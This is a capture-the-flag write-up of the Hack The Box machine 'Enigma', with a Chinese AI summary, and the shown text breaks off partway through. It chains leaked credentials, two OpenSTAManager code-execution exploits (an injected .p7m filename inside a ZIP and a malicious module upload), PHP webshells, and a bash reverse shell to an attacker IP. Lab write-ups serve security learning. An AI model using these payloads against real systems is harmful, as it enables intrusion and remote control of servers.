---
title: "HTB: Enigma"
source: https://0xdf.gitlab.io/2026/12/19/htb-enigma.html
source_host: 0xdf.gitlab.io
clip_date: 2026-12-20T02:46:14+08:00
trace_id: 49bac7cf-6071-48b2-a266-469e1cb5cf83
content_hash: e1b9f8fbda7653b6ceb869e34d7fa2616992a53782bf225b064d22d552b46952
status: synced
tags:
  - Linux安全
  - 漏洞分析
series: null
feed_source: 0xdf·HTB/逆向
ai_summary: TL;DR：从开放的 NFS 共享里拿到一组凭据，借此进入 Webmail、OpenSTAManager 和数据库，逐层横向移动；最后利用 OliveTin 的 password 参数命令注入，从 www-data 一路提升到 haris，直到 root。
ai_summary_style: key-points
images_status:
  total: 25
  succeeded: 22
  failed_urls:
    - https://www.hackthebox.com/badge/image/1893875
    - https://www.hackthebox.com/badge/image/109523
    - https://www.hackthebox.com/badge/image/260996
notion_page_id: 43b75244-d011-8115-b96a-f4134ad04d52
ioc:
  cves:
    - CVE-2025-69212
    - CVE-2026-27626
    - CVE-2026-38751
  cwes: []
  hashes: []
  domains: []
  tools: []
  techniques: []
---

> 💡 **AI 总结（key-points）**
>
> TL;DR：从开放的 NFS 共享里拿到一组凭据，借此进入 Webmail、OpenSTAManager 和数据库，逐层横向移动；最后利用 OliveTin 的 password 参数命令注入，从 www-data 一路提升到 haris，直到 root。
> 
> - **初始入口：** NFS 导出 `/srv/nfs/onboarding` 仅供挂载，其中 `New_Employee_Access.pdf` 给出 kevin 的 webmail 密码；该密码在 sarah 邮箱处复用，并暴露了 OpenSTAManager（`support_001.enigma.htb`）的 admin 凭据与版本 2.9.8。
> - **两条 RCE：** CVE-2025-69212 在 ZIP 内 `.p7m` 文件名中注入 `";cmd;echo "`，使 `openssl` 的 `exec` 被拼接利用，生成 webshell；CVE-2026-38751 则通过“工具→更新”上传包含 `MODULE` 描述文件和 php 文件的压缩包，解压后即可访问 `/modules/shell/shell.php`。
> - **横向到 haris：** `config.inc.php` 里有 MySQL 账号 `brollin`；`zz_users` 表存有 haris 的 bcrypt 哈希，需指定 `hashcat -m 3200` 并配合 rockyou 破解，得到密码 `bestfriends`，`su - haris` 成功（SSH 仅允许公钥）。
> - **提权前置：** 老密码在系统上复用；需自己在 `~/.ssh/authorized_keys` 里添加公钥才能 SSH 登录，并建立 `-L 1337:localhost:1337` 隧道（iptables 只丢弃 uid 33 发往 1337 的连接）。
> - **Root 利用：** OliveTin 3000.10.0 以 root 运行，`backup_database` 动作的 `password` 类型 `db_pass` 被直接拼入 shell；向 `/api/StartAction` 提交 `bindingId` 与 `x'; cp /bin/bash /tmp/0xdf; chmod 6777 /tmp/0xdf #`，再执行 `/tmp/0xdf -p` 即得 root。

[HTB: Enigma](https://0xdf.gitlab.io/2026/12/19/htb-enigma.html)

![](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/enigma-cover.webp)

Enigma starts with an open NFS share holding an onboarding document with webmail credentials for a new employee. That password is shared with another employee, whose mailbox has admin credentials for an instance of OpenSTAManager. I’ll show two ways to get execution through it, a command injection in how it handles filenames inside an uploaded zip archive, and a malicious module upload. From there I’ll find a hash in the database and crack it to pivot to the next user. For root, I’ll abuse a command injection in a password field in OliveTin, which is running as root on localhost.

## Box Info

[![enigma](https://0xdf.gitlab.io/icons/box-enigma.webp)](https://hackthebox.com/machines/enigma)

[enigma](https://hackthebox.com/machines/enigma)

Easy

Retire Date 19 Dec 2026

![Linux](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/85d7b9cda22fbe98.png)

OS ![Linux](https://0xdf.gitlab.io/icons/Linux.webp)

Rated Difficulty ![Rated difficulty for enigma](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/enigma-diff.webp)

![Rated difficulty for enigma](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8205a4d606cc3a34.png)

Radar Graph ![Radar chart for enigma](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/enigma-radar.webp)

![Radar chart for enigma](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ff434d529b19a48f.png)

User

00:03:08 [ahos6](https://app.hackthebox.com/users/1893875)

![⚠️ 图片托管失败 · ahos6](https://www.hackthebox.com/badge/image/1893875)

Root

00:17:04 [s30s0ft](https://app.hackthebox.com/users/109523)

![⚠️ 图片托管失败 · s30s0ft](https://www.hackthebox.com/badge/image/109523)

Creator [7u9y](https://app.hackthebox.com/users/260996)

![⚠️ 图片托管失败 · 7u9y](https://www.hackthebox.com/badge/image/260996)

## Recon

### Initial Scanning

`nmap` finds 13 open TCP ports:

```bash
oxdf@hacky$ sudo nmap -p- --reason --min-rate 10000 10.129.144.33
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-07 23:16 UTC
Nmap scan report for 10.129.144.33
Host is up, received echo-reply ttl 63 (0.021s latency).
Not shown: 65522 closed tcp ports (reset)
PORT      STATE SERVICE REASON
22/tcp    open  ssh     syn-ack ttl 63
80/tcp    open  http    syn-ack ttl 63
110/tcp   open  pop3    syn-ack ttl 63
111/tcp   open  rpcbind syn-ack ttl 63
143/tcp   open  imap    syn-ack ttl 63
993/tcp   open  imaps   syn-ack ttl 63
995/tcp   open  pop3s   syn-ack ttl 63
2049/tcp  open  nfs     syn-ack ttl 63
34359/tcp open  unknown syn-ack ttl 63
43471/tcp open  unknown syn-ack ttl 63
50123/tcp open  unknown syn-ack ttl 63
53801/tcp open  unknown syn-ack ttl 63
54293/tcp open  unknown syn-ack ttl 63

Nmap done: 1 IP address (1 host up) scanned in 7.75 seconds
oxdf@hacky$ sudo nmap -p 22,80,110,111,143,993,995,2049,34359,43471,50123,53801,54293 -sCV 10.129.144.33
Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-07 23:16 UTC
Nmap scan report for 10.129.144.33
Host is up (0.020s latency).

PORT      STATE SERVICE  VERSION
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
80/tcp    open  http     nginx 1.24.0 (Ubuntu)
|_http-title: Did not follow redirect to http://enigma.htb/
|_http-server-header: nginx/1.24.0 (Ubuntu)
110/tcp   open  pop3     Dovecot pop3d
|_pop3-capabilities: UIDL SASL TOP STLS AUTH-RESP-CODE CAPA RESP-CODES PIPELINING
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
111/tcp   open  rpcbind  2-4 (RPC #100000)
| rpcinfo:
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      36646/udp6  mountd
|   100005  1,2,3      38453/udp   mountd
|   100005  1,2,3      47193/tcp6  mountd
|   100005  1,2,3      53801/tcp   mountd
|   100021  1,3,4      40939/tcp6  nlockmgr
|   100021  1,3,4      43471/tcp   nlockmgr
|   100021  1,3,4      45369/udp   nlockmgr
|   100021  1,3,4      54934/udp6  nlockmgr
|   100024  1          34993/udp6  status
|   100024  1          43799/udp   status
|   100024  1          53829/tcp6  status
|   100024  1          54293/tcp   status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
143/tcp   open  imap     Dovecot imapd (Ubuntu)
|_imap-capabilities: IMAP4rev1 Pre-login ID ENABLE IDLE OK post-login LOGIN-REFERRALS STARTTLS more SASL-IR capabilities have LOGINDISABLEDA0001 LITERAL+ listed
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
993/tcp   open  ssl/imap Dovecot imapd (Ubuntu)
|_imap-capabilities: IMAP4rev1 ID AUTH=PLAINA0001 IDLE ENABLE Pre-login LOGIN-REFERRALS post-login more SASL-IR capabilities have OK LITERAL+ listed
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
995/tcp   open  ssl/pop3 Dovecot pop3d
|_pop3-capabilities: UIDL SASL(PLAIN) TOP RESP-CODES AUTH-RESP-CODE CAPA USER PIPELINING
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Not valid before: 2026-02-18T20:33:33
|_Not valid after:  2036-02-16T20:33:33
|_ssl-date: TLS randomness does not represent time
2049/tcp  open  nfs_acl  3 (RPC #100227)
34359/tcp open  mountd   1-3 (RPC #100005)
43471/tcp open  nlockmgr 1-4 (RPC #100021)
50123/tcp open  mountd   1-3 (RPC #100005)
53801/tcp open  mountd   1-3 (RPC #100005)
54293/tcp open  status   1 (RPC #100024)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 15.35 seconds
```

Based on the [OpenSSH and Nginx](https://0xdf.gitlab.io/cheatsheets/os#ubuntu) versions, the host is likely running Ubuntu 24.04 Noble LTS.

All of the ports show a TTL of 63, which matches the [expected TTL](https://0xdf.gitlab.io/cheatsheets/os#os-identification) for Linux one hop away.

There’s a redirect to `enigma.htb` on port 80. I’ll use `ffuf` to bruteforce for subdomains that respond differently, but not find any. I’ll update my `hosts` file:

```
10.129.144.33 enigma.htb
```

I’ll rescan port 80 with the hostname, but not find anything interesting.

POP3 (110), IMAP (143), IMAPS (993), and POP3S (995) are all related to the Dovecot email server.

RPC (111), NFS (2049), and all the high ports are related to NFS.

### enigma.htb - TCP 80

#### Site

The site is for an enterprise IT consultant / MSP:

![](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-f260e465915c.webp) ![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

Every link on the page leads elsewhere on the page. There’s a contact email, `support@enigma.htb`, but nothing else interesting here.

#### Tech Stack

The HTTP response headers show just Nginx:

```yaml
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Date: Mon, 07 Dec 2026 23:35:21 GMT
Content-Type: text/html
Last-Modified: Thu, 19 Feb 2026 20:16:05 GMT
Connection: keep-alive
ETag: W/"69976f85-799d"
Content-Length: 31133
```

The main page loads as `/index.html`, suggesting a static page.

The 404 page matches the default [Nginx 404](https://0xdf.gitlab.io/cheatsheets/404#nginx):

![Default nginx 404 Not Found page showing nginx/1.24.0 (Ubuntu)](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-a06f8c4cfe22.webp)

#### Directory Brute Force

I’ll run `feroxbuster` against the site, and include `-x html`:

```sql
oxdf@hacky$ feroxbuster -u http://enigma.htb -x html

 ___  ___  __   __     __      __         __   ___
|__  |__  |__) |__) | /  `    /  \ \_/ | |  \ |__
|    |___ |  \ |  \ | \__,    \__/ / \ | |__/ |___
by Ben "epi" Risher 🤓                 ver: 2.11.0
───────────────────────────┬──────────────────────
 🎯  Target Url            │ http://enigma.htb
 🚀  Threads               │ 50
 📖  Wordlist              │ /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt
 👌  Status Codes          │ All Status Codes!
 💥  Timeout (secs)        │ 7
 🦡  User-Agent            │ feroxbuster/2.11.0
 🔎  Extract Links         │ true
 💲  Extensions            │ [html]
 🏁  HTTP methods          │ [GET]
 🔃  Recursion Depth       │ 4
 🎉  New Version Available │ https://github.com/epi052/feroxbuster/releases/latest
───────────────────────────┴──────────────────────
 🏁  Press [ENTER] to use the Scan Management Menu™
──────────────────────────────────────────────────
404      GET        7l       12w      162c Auto-filtering found 404-like response and created new filter; toggle off with --dont-filter
200      GET     1195l     2955w    31133c http://enigma.htb/
200      GET     1195l     2955w    31133c http://enigma.htb/index.html
[####################] - 26s    30000/30000   0s      found:2       errors:0
[####################] - 25s    30000/30000   1203/s  http://enigma.htb/
```

Nothing at all.

### NFS - TCP 2049+

I can list the available mounts on the NFS share:

```
oxdf@hacky$ showmount -e 10.129.144.33
Export list for 10.129.144.33:
/srv/nfs/onboarding *
```

There’s a single share named `onboarding`. I’ll mount it:

```ruby
oxdf@hacky$ sudo mount -t nfs 10.129.144.33:/srv/nfs/onboarding /mnt/
oxdf@hacky$ ls /mnt/
New_Employee_Access.pdf
```

It has a single PDF. It has credentials for a new user, Kevin Mitchell:

![New employee access PDF for Kevin Mitchell with webmail URL mail001.enigma.htb, username kevin, and password Enigma2024!](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/8e40d7dcb3d414b1.png)

![New employee access PDF for Kevin Mitchell with webmail URL mail001.enigma.htb, username kevin, and password Enigma2024!](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-8e40d7dcb3d4.webp)

There’s a new subdomain, `mail001.enigma.htb`, which I can add to my `hosts` file:

```
10.129.144.33 enigma.htb mail001.enigma.htb
```

There are also creds for the username kevin. I can try this, as well as 2025 and 2026 over SSH, but it doesn’t work:

```java
oxdf@hacky$ sshpass -p 'Enigma2024!' ssh kevin@enigma.htb
Warning: Permanently added 'enigma.htb' (ED25519) to the list of known hosts.
kevin@enigma.htb: Permission denied (publickey).
oxdf@hacky$ sshpass -p 'Enigma2025!' ssh kevin@enigma.htb
kevin@enigma.htb: Permission denied (publickey).
oxdf@hacky$ sshpass -p 'Enigma2026!' ssh kevin@enigma.htb
kevin@enigma.htb: Permission denied (publickey).
```

The `(publickey)` in the response shows that the server only accepts key-based authentication, so no password will work here.

There’s also an email, `it@enigma.htb`.

### mail001.enigma.htb

#### Site

The site offers a [Roundcube](https://roundcube.net/) login page:

![Roundcube Webmail login form](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/c7b3f69ad923150f.png)

![Roundcube Webmail login form](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-c7b3f69ad923.webp)

#### Tech Stack

The HTTP response headers show a `roundcube_sessid` cookie set on initial visit:

```yaml
HTTP/1.1 200 OK
Server: nginx/1.24.0 (Ubuntu)
Date: Mon, 07 Dec 2026 23:38:30 GMT
Content-Type: text/html; charset=UTF-8
Connection: keep-alive
Set-Cookie: roundcube_sessid=7hvrbrp2katmueeb543mg11767; path=/; HttpOnly
Expires: Mon, 07 Dec 2026 23:38:30 GMT
Last-Modified: Mon, 07 Dec 2026 23:38:30 GMT
Cache-Control: private, no-cache, no-store, must-revalidate, post-check=0, pre-check=0
Pragma: no-cache
X-Frame-Options: sameorigin
Content-Language: en
Content-Length: 5327
```

There is no 404 page, as anything unexpected just loads this login page.

The Roundcube version is 1.6.16:

```
oxdf@hacky$ curl -s http://mail001.enigma.htb/0asd/ | grep -o '"rcversion":[0-9]*'
"rcversion":10616
```

This version is stored as major \* 10000 + minor \* 100 + patch.

I’ll skip the directory brute force.

## Shell as www-data

### OpenSTAManager Access

#### Webmail As Kevin

The creds from the PDF for kevin (password “Enigma2024!”) work to log in:

![Roundcube inbox for kevin with one email from sarah@enigma.htb titled Welcome to Enigma Corp, Kevin!](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7b09de051c968b10.png)

![Roundcube inbox for kevin with one email from sarah@enigma.htb titled Welcome to Enigma Corp, Kevin!](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-7b09de051c96.webp)

kevin has a single email, from `sarah@enigma.htb`:

![Welcome email from Sarah in Accounts saying access credentials will arrive via the company shared drive](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1e51c5deb35cd595.png)

![Welcome email from Sarah in Accounts saying access credentials will arrive via the company shared drive](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-1e51c5deb35c.webp)

There’s nothing interesting in the message itself.

#### Webmail As Sarah

Kevin’s email does provide another address at `enigma.htb`. I also have `support` (from the main site) and `it`, but I am unable to guess passwords for them. With Sarah, however, the “Enigma2024!” password also works:

![Roundcube inbox for sarah with one email from it@enigma.htb titled Re: OpenSTAManager Access Request](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/1d663ece3e7a0a14.png)

![Roundcube inbox for sarah with one email from it@enigma.htb titled Re: OpenSTAManager Access Request](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-1d663ece3e7a.webp)

Sarah also has a single email, from `it`:

![Email from IT Support giving the URL support\_001.enigma.htb with username admin and password Ne3s4rtars78s](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ba9a9bb4c00061b8.png)

![Email from IT Support giving the URL support\_001.enigma.htb with username admin and password Ne3s4rtars78s](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-ba9a9bb4c000.webp)

This gives a new subdomain and creds for [OpenSTAManager](https://openstamanager.com/), an open source management tool for technical assistance and invoicing.

#### OpenSTAManager

I’ll add the new subdomain to my `hosts` file:

```
10.129.144.33 enigma.htb mail001.enigma.htb support_001.enigma.htb
```

Visiting the page shows a login form:

![OpenSTAManager login form](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/5825ec4b2b2db9d2.png)

![OpenSTAManager login form](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-5825ec4b2b2d.webp)

Entering the creds from the email loads the application:

![OpenSTAManager dashboard logged in as admin, with a menu sidebar, empty summary widgets, and a weekly calendar](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/df0b5dc9eac2e099.png)

![OpenSTAManager dashboard logged in as admin, with a menu sidebar, empty summary widgets, and a weekly calendar](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-df0b5dc9eac2.webp)

There isn’t any useful information here, other than the version, which is in the page footer:

![Page footer showing Version 2.9.8](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d4570e2dc311655d.png)

![Page footer showing Version 2.9.8](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-d4570e2dc311.webp)

Searching for CVEs in this version of OpenSTAManager, there are a bunch. Two jump out as especially interesting, as both offer code execution from the authenticated access I already have:

-   CVE-2025-69212
-   CVE-2026-38751

### RCE via CVE-2025-69212

#### Background

NIST describes [CVE-2025-69212](https://nvd.nist.gov/vuln/detail/cve-2025-69212) as:

> OpenSTAManager is an open source management software for technical assistance and invoicing. In 2.9.8 and earlier, a critical OS Command Injection vulnerability exists in the P7M (signed XML) file decoding functionality. An authenticated attacker can upload a ZIP file containing a.p7m file with a malicious filename to execute arbitrary system commands on the server.

The application doesn’t properly sanitize `.p7m` filenames inside zips such that an attacker can get command injection using a malicious name.

[This advisory](https://github.com/advisories/GHSA-25fp-8w8p-mx36) shows the vulnerable PHP code:

```php
public static function decodeP7M($file)
{
    $directory = pathinfo($file, PATHINFO_DIRNAME);
    $content = file_get_contents($file);

    $output_file = $directory.'/'.basename($file, '.p7m');

    try {
        if (function_exists('exec')) {
            // VULNERABLE - No input sanitization!
            exec('openssl smime -verify -noverify -in "'.$file.'" -inform DER -out "'.$output_file.'"', $output, $cmd);
```

It puts the filename directly into a string that is passed to `exec`.

#### Create Webshell

I’ll use Python to create a payload (based on commands shown in the advisory):

```python
oxdf@hacky$ uv run python
Python 3.13.7 (main, Sep 18 2025, 19:47:49) [Clang 20.1.4 ] on linux
Type "help", "copyright", "credits" or "license" for more information.
>>> import zipfile
>>> cmd = "cd files && echo '<?php system($_REQUEST[\"c\"]); ?>' > 0xdf.php"
>>> malicious_filename = f'invoice.p7m";{cmd};echo ".p7m'
>>> with zipfile.ZipFile('webshell.zip', 'w') as zf:
...     zf.writestr(malicious_filename, b"DUMMY_P7M_CONTENT")
...
```

The `"` after `invoice.p7m` closes the quoted `-in` argument in the `exec` string, and the `;` starts my command, which writes a webshell into the `files` directory. The command can’t contain a `/`, as PHP would treat it as a directory separator in the filename when extracting the archive, so I’ll `cd files` rather than write to `files/0xdf.php`. The trailing `echo ".p7m` opens a new quote that pairs with the closing one from the original command, so the rest of the line is still valid shell.

In the application, I’ll go to the “Sales invoices” tab in the left menu bar, and then the “Importazione FE” Plug-in in the right bar to get the upload form. I’ll give it the payload:

![OpenSTAManager Sales invoices page with numbered steps: Sales invoices in the left menu, the Importazione FE plug-in on the right, and webshell.zip selected in the ZIP upload form](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/cf00f5858abf6d82.png)

![OpenSTAManager Sales invoices page with numbered steps: Sales invoices in the left menu, the Importazione FE plug-in on the right, and webshell.zip selected in the ZIP upload form](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-cf00f5858abf.webp)

It’ll fail with an error:

![Error popup reading Start tag expected, less-than sign not found](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/77c9b86b96b36d34.png)

![Error popup reading Start tag expected, less-than sign not found](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-77c9b86b96b3.webp)

That’s the application failing to parse my dummy file as XML, which happens after the `openssl` command with my injection has already run. The webshell is there:

```
oxdf@hacky$ curl http://support_001.enigma.htb/files/0xdf.php?c=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### RCE via CVE-2026-38751

#### Background

NIST describes [CVE-2026-38751](https://nvd.nist.gov/vuln/detail/cve-2026-38751) as:

> OpenSTAManager version 2.10 and earlier contains an arbitrary file upload vulnerability in the module update functionality (modules/aggiornamenti/upload_modules.php)

This is quite vague. There’s a link to a POC on the NIST page, but it’s no longer available. However, the `readme.md` is available via the [Wayback Machine](https://web.archive.org/web/20260505045406/https://github.com/fuutianyii/poc):

![Wayback Machine capture of the fuutianyii/poc GitHub repo for CVE-2026-38751, listing poc.py, poc.zip, and readme.md above a README describing OpenSTAManager](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/edecb17f14e1b3d9.png)

![Wayback Machine capture of the fuutianyii/poc GitHub repo for CVE-2026-38751, listing poc.py, poc.zip, and readme.md above a README describing OpenSTAManager](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-edecb17f14e1.webp)

The `poc.py` file isn’t archived, but the `readme.md` has the steps to create the exploit, a malicious module upload.

#### Create Webshell

I’ll create the dummy `MODULE` file described in the POC, along with a simple webshell on my host:

```php
oxdf@hacky$ cat MODULE 
name = "shell"
directory = "shell"
version = "1.0"
compatibility = "2.10"
options = ""
icon = "fa fa-bug"
parent = "Dashboard"
oxdf@hacky$ cat shell.php 
<?php system($_REQUEST["cmd"]); ?>
```

I’ll zip these into an archive:

```
oxdf@hacky$ zip 0xdf.zip MODULE shell.php 
  adding: MODULE (deflated 22%)
  adding: shell.php (stored 0%)
```

On the site, under “Tools” –> “Updates” there’s a form titled “Installa Aggiornamenti” where I can give the application the archive:

![OpenSTAManager Updates page under Tools, with 0xdf.zip selected in the Installa Aggiornamenti form and the proceed checkbox ticked](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/ae06115c6492610e.png)

![OpenSTAManager Updates page under Tools, with 0xdf.zip selected in the Installa Aggiornamenti form and the proceed checkbox ticked](https://pub-4caceed5c57c4466b559b0834d2806c9.r2.dev/img/htb-enigma-ae06115c6492.webp)

Once I hit “Carica aggiornamento”, it uploads. The application unpacks the archive into a directory in `modules` named by the `directory` value in `MODULE`, without restricting what kind of files come with it, so my PHP file lands in the web root at `modules/shell`:

```
oxdf@hacky$ curl http://support_001.enigma.htb/modules/shell/shell.php?cmd=id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

### Shell

From either webshell, I can send a [bash reverse shell](https://www.youtube.com/watch?v=OjkVep2EIlw):

```
oxdf@hacky$ curl http://support_001.enigma.htb/modules/shell/shell.php --data-urlencode 'cmd=bash -c "bash -i >& /dev/tcp/10.10.15.169/443 0>&1"'
```

This just hangs, but a shell connects to my listening `nc`:

```ruby
oxdf@hacky$ nc -lnvp 443
Listening on 0.0.0.0 443
Connection received on 10.129.144.33 58084
bash: cannot set terminal process group (1536): Inappropriate ioctl for device
bash: no job control in this shell
www-data@enigma:~/html/openstamanager/modules/shell$ 
```

I’ll upgrade my shell using the [standard trick](https://www.youtube.com/watch?v=DqE6DxqJg8Q):

```ruby
www-data@enigma:~/html/openstamanager/modules/shell$ script /dev/null -c bash
script /dev/null -c bash
Script started, output log file is '/dev/null'.
www-data@enigma:~/html/openstamanager/modules/shell$ ^Z
[1]+  Stopped                 nc -lnvp 443
oxdf@hacky$ stty raw -echo; fg
nc -lnvp 443
            ‍reset
reset: unknown terminal type unknown
Terminal type? screen
www-data@enigma:~/html/openstamanager/modules/shell$
```

## Shell as haris

### Enumeration

#### Users

`/home` has four user directories:

```
www-data@enigma:/home$ ls
haris  it  kevin  sarah
```

www-data can’t access any of them. Only haris and root have shells configured in `passwd`:

```bash
www-data@enigma:/$ cat /etc/passwd | grep 'sh$'
root:x:0:0:root:/root:/bin/bash
haris:x:1000:1000:,,,:/home/haris:/bin/bash
```

The other three are set up as `nologin`, which is very unusual:

```typescript
www-data@enigma:/$ cat /etc/passwd | grep -e ^it -e ^kevin -e ^sarah
kevin:x:1001:1001::/home/kevin:/usr/sbin/nologin
sarah:x:1002:1002::/home/sarah:/usr/sbin/nologin
it:x:1003:1003::/home/it:/usr/sbin/nologin
```

All three are set up just to have mail accounts in Roundcube (I can verify as root).

#### Web

The www-data user’s home directory is `/var/www`. This directory has the default `html` directory, as well as one more:

```
www-data@enigma:~$ ls
html  olivetin
```

I’ll come back to `olivetin` for root.

In `html`, the OpenSTAManager application is in `openstamanager`:

```ruby
www-data@enigma:~/html/openstamanager$ ls
CHANGELOG.md       assets              info.php           pdfgen.php
FUNDING.yml        checksum.json       lib                plugins
KNOWN-ISSUES.md    composer.json       locale             publiccode.yml
LICENSE            composer.lock       log.php            rector.php
README.md          config              logs               reset.php
REVISION           config.example.php  mail.php           settings.json
SECURITY.md        config.inc.php      manifest.json      shared_editor.php
VERSION            config.php          mariadb_10_x.json  shortcuts.php
actions.php        controller.php      modules            src
add.php            core.php            modules.json       templates
ajax.php           cron.php            mysql.json         token_login.php
ajax_complete.php  editor.php          mysql_8_3.json     update
ajax_dataload.php  files               node_modules       vendor
ajax_search.php    gulpfile.js         oauth2.php         view.php
ajax_select.php    include             oauth2_login.php   views.json
api                index.php           package.json       yarn.lock
```

There are two other website directories in `/var/www/html`:

```
www-data@enigma:~/html$ ls
index.nginx-debian.html  main  openstamanager  roundcube
```

`main` has the static page for the root domain. `roundcube` is the webmail application.

Both Roundcube and OpenSTAManager have database connection information and tables to inspect. The interesting data comes from OpenSTAManager. I’ll find the database connection information in `config.inc.php`:

```php
<?php

/*
 * OpenSTAManager: il software gestionale open source per l'assistenza tecnica e la fatturazione
 * Copyright (C) DevCode s.r.l.
 *
 * This program is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * This program is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with this program. If not, see <https://www.gnu.org/licenses/>.
 */

// Impostazioni di base per l'accesso al database
$db_host = 'localhost';
$db_username = 'brollin';
$db_password = 'Fri3nds@9099';
$db_name = 'openstamanager';
// $port = '|port|';
$db_options = [
    // 'sort_buffer_size' => '2M',
];

// Tema selezionato per il front-end
$theme = 'default';

// Impostazioni di sicurezza
$redirectHTTPS = false; // Redirect automatico delle richieste da HTTP a HTTPS
$disableCSRF = true; // Protezione contro CSRF

// Impostazioni di debug
$debug = false;

$disable_hooks = false;

// Permette di accedere solo con un ip (da utilizzare per manutenzione)
$maintenance_ip = '';

// Personalizzazione dei gestori dei tag personalizzati
$HTMLWrapper = null;
$HTMLHandlers = [];
$HTMLManagers = [];

// Lingua del progetto (per la traduzione e la conversione numerica)
$lang = 'en_GB';
// Personalizzazione della formattazione di timestamp, date e orari
$formatter = [
    'timestamp' => 'd/m/Y H:i',
    'date' => 'd/m/Y',
    'time' => 'H:i',
    'number' => [
        'decimals' => ',',
        'thousands' => '',
    ],
];

// Ulteriori file CSS e JS da includere
$assets = [
    'css' => [],
    'print' => [],
    'js' => [],
];

// Configura il limite di tempo di esecuzione del file cron.php
$php_time_limit = '';
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

#### Database

I’ll connect to the database using the `mysql` binary on Enigma and the creds from the config file:

```python
www-data@enigma:~$ mysql -u brollin -pFri3nds@9099 -h localhost openstamanager
mysql: [Warning] Using a password on the command line interface can be insecure.
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Welcome to the MySQL monitor.  Commands end with ; or \g.
Your MySQL connection id is 5280
Server version: 8.0.46-0ubuntu0.24.04.3 (Ubuntu)

Copyright (c) 2000, 2026, Oracle and/or its affiliates.

Oracle is a registered trademark of Oracle Corporation and/or its
affiliates. Other names may be trademarks of their respective
owners.

